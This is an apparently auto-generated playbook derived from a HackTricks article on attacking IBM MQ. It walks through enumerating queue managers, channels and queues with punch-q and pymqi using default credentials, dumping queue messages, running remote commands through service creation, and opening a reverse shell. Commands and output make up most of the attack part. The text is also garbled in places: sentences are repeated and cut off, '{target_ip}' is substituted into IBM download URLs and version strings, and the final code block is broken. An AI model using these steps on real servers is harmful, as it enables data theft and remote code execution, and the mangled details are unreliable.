# 1414 - Pentesting IBM MQ

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-BEF7080DD60678F2`
> Repository: shishirsub10/hacktricks
> Original path: network-services-pentesting/1414-pentesting-ibmmq.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/network-services-pentesting/1414-pentesting-ibmmq.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

IBM MQ is an IBM technology to manage message queues. As other message broker technologies, it is dedicated to receive, store, process and classify information between producers and consumers. By default, it exposes IBM MQ TCP port 1414. Sometimes, HTTP REST API can be exposed on port 9443. Metrics (Prometheus) could also be accessed from TCP port 9157. The IBM MQ TCP port 1414 can be used to manipulate messages, queues, channels, ... but also to control the instance. IBM provides a large technical documentation available on https://www.ibm.com/docs/en/ibm-mq.

## Concept

IBM MQ is an IBM technology to manage message queues. As other message broker technologies, it is dedicated to receive, store, process and classify information between producers and consumers. By default, it exposes IBM MQ TCP port 1414. Sometimes, HTTP REST API can be exposed on port 9443. Metrics (Prometheus) could also be accessed from TCP port 9157. The IBM MQ TCP port 1414 can be used to manipulate messages, queues, channels, ... but also to control the instance. IBM provides a large technical documentation available on https://www.ibm.com/docs/en/ibm-mq.

## Objective

Reproduce the documented solution for 1414 - Pentesting IBM MQ and recover the flag.

## Prerequisites

- If you want to test the IBM MQ behavior and exploits, you can set up a local environment based on Docker: 1. Having an account on ibm.com and cloud.ibm.com. 2. Create a containerized IBM MQ with: By default, the authentication is enabled, the username is admin and the password is passw0rd (Environment variable MQ_ADMIN_PASSWORD). Here, the queue manager name has been set to MYQUEUEMGR (variable MQ

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Installing pymqi
- Queue Manager
- Channels
- Channels (command 2)

## Tools

python, file, radare2, docker, dig

## Phases

### analysis: Installing pymqi

IBM MQ dependencies needs to be installed and loaded: 1. Create an account (IBMid) on https://login.ibm.com/. 2. Download IBM MQ libraries from https://www.ibm.com/support/fixcentral/swg/selectFixes?parent=ibm%7EWebSphere&product=ibm/WebSphere/WebSphere+MQ&release={target_ip}&platform=All&function=fixId&fixids={target_ip}-IBM-MQC-*,{target_ip}-IBM-MQ-Install-Java-All,{target_ip}-IBM-MQ-Java-InstallRA&useReleaseAsTarget=true&includeSupersedes=0&source=fc. For Linux x86_64 it is {target_ip}-IBM-MQC-LinuxX64.tar.gz. 3

```bash
sudo rpm --prefix /opt/mqm -ivh --nodeps --force-debian MQSeriesRuntime-9.0.0-4.x86_64.rpm
sudo rpm --prefix /opt/mqm -ivh --nodeps --force-debian MQSeriesClient-9.0.0-4.x86_64.rpm
sudo rpm --prefix /opt/mqm -ivh --nodeps --force-debian MQSeriesSDK-9.0.0-4.x86_64.rpm
```

### analysis: Queue Manager

Sometimes, there is no protection against getting the Queue Manager name:

```bash
❯ sudo docker run --rm -ti leonjza/punch-q --host {target_ip} --port 1414 discover name
Queue Manager name: MYQUEUEMGR
```

### analysis: Channels

punch-q is using an internal (modifiable) wordlist to find existing channels. Usage example: It happens that some IBM MQ instances accept unauthenticated MQ requests, so --username / --password is not needed. Of course, access rights can also vary. As soon as we get one channel name (here: DEV.ADMIN.SVRCONN), we can enumerate all other channels. The enumeration can basically be done with this code snippet code/examples/dis_channels.py from pymqi: ... But punch-q also embed that part (with more i

```bash
❯ sudo docker run --rm -ti leonjza/punch-q --host {target_ip} --port 1414 --username admin --password passw0rd discover channels
"DEV.ADMIN.SVRCONN" exists and was authorised.
"SYSTEM.AUTO.SVRCONN" might exist, but user was not authorised.
"SYSTEM.DEF.SVRCONN" might exist, but user was not authorised.
```

### analysis: Channels (command 2)

punch-q is using an internal (modifiable) wordlist to find existing channels. Usage example: It happens that some IBM MQ instances accept unauthenticated MQ requests, so --username / --password is not needed. Of course, access rights can also vary. As soon as we get one channel name (here: DEV.ADMIN.SVRCONN), we can enumerate all other channels. The enumeration can basically be done with this code snippet code/examples/dis_channels.py from pymqi: ... But punch-q also embed that part (with more i

```python
import logging
import pymqi

logging.basicConfig(level=logging.INFO)

queue_manager = 'MYQUEUEMGR'
channel = 'DEV.ADMIN.SVRCONN'
host = '{target_ip}'
port = '1414'
conn_info = '%s(%s)' % (host, port)
user = 'admin'
password = <REDACTED_SECRET>'

prefix = '*'

args = {pymqi.CMQCFC.MQCACH_CHANNEL_NAME: prefix}

qmgr = pymqi.connect(queue_manager, channel, conn_info, user, password)
pcf = pymqi.PCFExecute(qmgr)

try:
    response = pcf.MQCMD_INQUIRE_CHANNEL(args)
except pymqi.MQMIError as e:
    if e.comp == pymqi.CMQC.MQCC_FAILED and e.reason == pymqi.CMQC.MQRC_UNKNOWN_OBJECT_NAME:
        logging.info('No channels matched prefix `%s`' % prefix)
    else:
        raise
else:
    for channel_info in response:
        channel_name = channel_info[pymqi.CMQCFC.MQCACH_CHANNEL_NAME]
        logging.info('Found channel `%s`' % channel_name)

qmgr.disconnect()
```

### analysis: Channels (command 3)

punch-q is using an internal (modifiable) wordlist to find existing channels. Usage example: It happens that some IBM MQ instances accept unauthenticated MQ requests, so --username / --password is not needed. Of course, access rights can also vary. As soon as we get one channel name (here: DEV.ADMIN.SVRCONN), we can enumerate all other channels. The enumeration can basically be done with this code snippet code/examples/dis_channels.py from pymqi: ... But punch-q also embed that part (with more i

```bash
❯ sudo docker run --rm -ti leonjza/punch-q --host {target_ip} --port 1414 --username admin --password passw0rd --channel DEV.ADMIN.SVRCONN show channels -p '*'
Showing channels with prefix: "*"...

| Name                 | Type              | MCA UID | Conn Name | Xmit Queue | Description     | SSL Cipher |
|----------------------|-------------------|---------|-----------|------------|-----------------|------------|
| DEV.ADMIN.SVRCONN    | Server-connection |         |           |            |                 |            |
| DEV.APP.SVRCONN      | Server-connection | app     |           |            |                 |            |
| SYSTEM.AUTO.RECEIVER | Receiver          |         |           |            | Auto-defined by |            |
| SYSTEM.AUTO.SVRCONN  | Server-connection |         |           |            | Auto-defined by |            |
| SYSTEM.DEF.AMQP      | AMQP              |         |           |            |                 |            |
| SYSTEM.DEF.CLUSRCVR  | Cluster-receiver  |         |           |            |                 |            |
| SYSTEM.DEF.CLUSSDR   | Cluster-sender    |         |           |            |                 |            |
| SYSTEM.DEF.RECEIVER  | Receiver          |         |           |            |                 |            |
| SYSTEM.DEF.REQUESTER | Requester         |         |           |            |                 |            |
| SYSTEM.DEF.SENDER    | Sender            |         |           |            |                 |            |
| SYSTEM.DEF.SERVER    | Server            |         |           |            |                 |            |
| SYSTEM.DEF.SVRCONN   | Server-connection |         |           |            |                 |            |
| SYSTEM.DEF.CLNTCONN  | Client-connection |         |           |            |                 |            |
```

### analysis: Queues

There is a code snippet with pymqi (dis_queues.py) but punch-q permits to retrieve more pieces of info about the queues:

```bash
❯ sudo docker run --rm -ti leonjza/punch-q --host {target_ip} --port 1414 --username admin --password passw0rd --channel DEV.ADMIN.SVRCONN show queues -p '*'
Showing queues with prefix: "*"...
| Created   | Name                 | Type   | Usage   | Depth  | Rmt. QM | Rmt. Qu | Description                       |
|           |                      |        |         |        | GR Name | eue Nam |                                   |
|           |                      |        |         |        |         | e       |                                   |
|-----------|----------------------|--------|---------|--------|---------|---------|-----------------------------------|
| 2023-10-1 | DEV.DEAD.LETTER.QUEU | Local  | Normal  | 0      |         |         |                                   |
| 0 18.35.1 | E                    |        |         |        |         |         |                                   |
| 9         |                      |        |         |        |         |         |                                   |
| 2023-10-1 | DEV.QUEUE.1          | Local  | Normal  | 0      |         |         |                                   |
| 0 18.35.1 |                      |        |         |        |         |         |                                   |
| 9         |                      |        |         |        |         |         |                                   |
| 2023-10-1 | DEV.QUEUE.2          | Local  | Normal  | 0      |         |         |                                   |
| 0 18.35.1 |                      |        |         |        |         |         |                                   |
| 9         |                      |        |         |        |         |         |                                   |
| 2023-10-1 | DEV.QUEUE.3          | Local  | Normal  | 0      |         |         |                                   |
| 0 18.35.1 |                      |        |         |        |         |         |                                   |
| 9         |                      |        |         |        |         |         |                                   |
# Truncated
```

### exfiltration: Dump messages

You can target queue(s)/channel(s) to sniff out / dump messages from them (non-destructive operation). *Examples:* Do not hesitate to iterate on all identified queues.

```bash
❯ sudo docker run --rm -ti leonjza/punch-q --host {target_ip} --port 1414 --username admin --password passw0rd --channel DEV.ADMIN.SVRCONN messages sniff
```

### exfiltration: Dump messages (command 2)

You can target queue(s)/channel(s) to sniff out / dump messages from them (non-destructive operation). *Examples:* Do not hesitate to iterate on all identified queues.

```bash
❯ sudo docker run --rm -ti leonjza/punch-q --host {target_ip} --port 1414 --username admin --password passw0rd --channel DEV.ADMIN.SVRCONN messages dump
```

### analysis: Code execution

Some details before continuing: IBM MQ can be controlled though multiple ways: MQSC, PCF, Control Command. Some general lists can be found in IBM MQ documentation. PCF (*Programmable Command Formats*) is what we are focused on to interact remotely with the instance. punch-q and furthermore pymqi are based on PCF interactions. You can find a list of PCF commands: From PCF documentation, and from constants. One interesting command is MQCMD_CREATE_SERVICE and its documentation is available here. It

```bash
❯ sudo docker run --rm -ti leonjza/punch-q --host {target_ip} --port 1414 --username admin --password passw0rd --channel DEV.ADMIN.SVRCONN command execute --cmd "/bin/sh" --args "-c id"
```

### analysis: Code execution (command 2)

Some details before continuing: IBM MQ can be controlled though multiple ways: MQSC, PCF, Control Command. Some general lists can be found in IBM MQ documentation. PCF (*Programmable Command Formats*) is what we are focused on to interact remotely with the instance. punch-q and furthermore pymqi are based on PCF interactions. You can find a list of PCF commands: From PCF documentation, and from constants. One interesting command is MQCMD_CREATE_SERVICE and its documentation is available here. It

```bash
❯ sudo docker run --rm -ti leonjza/punch-q --host {target_ip} --port 1414 --username admin --password passw0rd --channel DEV.ADMIN.SVRCONN command execute --cmd "/bin/doesnotexist" --arg
s "whatever"
Command: /bin/doesnotexist
Arguments: -c id
Service Name: 6e3ef5af652b4436

Creating service...
Starting service...
The program '/bin/doesnotexist' is not available on the remote system.
Giving the service 0 second(s) to live...
Cleaning up service...
Done
```

### analysis: Code execution (command 3)

Some details before continuing: IBM MQ can be controlled though multiple ways: MQSC, PCF, Control Command. Some general lists can be found in IBM MQ documentation. PCF (*Programmable Command Formats*) is what we are focused on to interact remotely with the instance. punch-q and furthermore pymqi are based on PCF interactions. You can find a list of PCF commands: From PCF documentation, and from constants. One interesting command is MQCMD_CREATE_SERVICE and its documentation is available here. It

```bash
❯ sudo docker run --rm -ti leonjza/punch-q --host {target_ip} --port 1414 --username admin --password passw0rd --channel DEV.ADMIN.SVRCONN command reverse -i {target_ip} -p 4444
```

### analysis: Custom PCF

You can dig into the IBM MQ documentation and directly use pymqi python library to test specific PCF command not implemented in punch-q. Example: If you cannot find the constant names, you can refer to the IBM MQ documentation. Example for MQCMD_REFRESH_CLUSTER (Decimal = 73). It needs the parameter MQCA_CLUSTER_NAME (Decimal = 2029) which can be * (Doc: ):* python import pymqi queue_manager = 'MYQUEUEMGR' channel = 'DEV.ADMIN.SVRCONN' host = '{target_ip}' port = '1414' conn_info = '%s(%s)' % (ho

```python
import pymqi

queue_manager = 'MYQUEUEMGR'
channel = 'DEV.ADMIN.SVRCONN'
host = '{target_ip}'
port = '1414'
conn_info = '%s(%s)' % (host, port)
user = 'admin'
password = <REDACTED_SECRET>'

qmgr = pymqi.connect(queue_manager, channel, conn_info, user, password)
pcf = pymqi.PCFExecute(qmgr)

try:
    # Replace here with your custom PCF args and command
    # The constants can be found in pymqi/code/pymqi/CMQCFC.py
    args = {pymqi.CMQCFC.xxxxx: "value"}
    response = pcf.MQCMD_CUSTOM_COMMAND(args)
except pymqi.MQMIError as e:
    print("Error")
else:
    # Process response

qmgr.disconnect()
```

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `network-services-pentesting/1414-pentesting-ibmmq.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/network-services-pentesting/1414-pentesting-ibmmq.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
